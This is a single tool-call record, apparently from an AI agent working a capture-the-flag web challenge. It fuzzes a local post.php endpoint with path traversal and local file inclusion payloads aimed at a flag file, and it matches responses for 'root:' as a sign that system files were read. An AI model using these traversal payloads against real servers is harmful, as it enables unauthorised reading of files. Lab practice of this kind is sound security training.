# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":400,"max-requests":8,"regexp-match":"Post not found|FLAG\\{|\\w+\\{|root:","url":"http://127.0.0.1:32875/post.php?id={{params(payload)}}","variables":{"payload":["FLAG.php","flag.php","FLAG","..//FLAG.php/x","..//..//..//FLAG.php","../....//FLAG.php",".../..//FLAG.php","..%2F..%2FFLAG.php"]}},"identifier":"lfi_bare_flag_in_posts"}
```

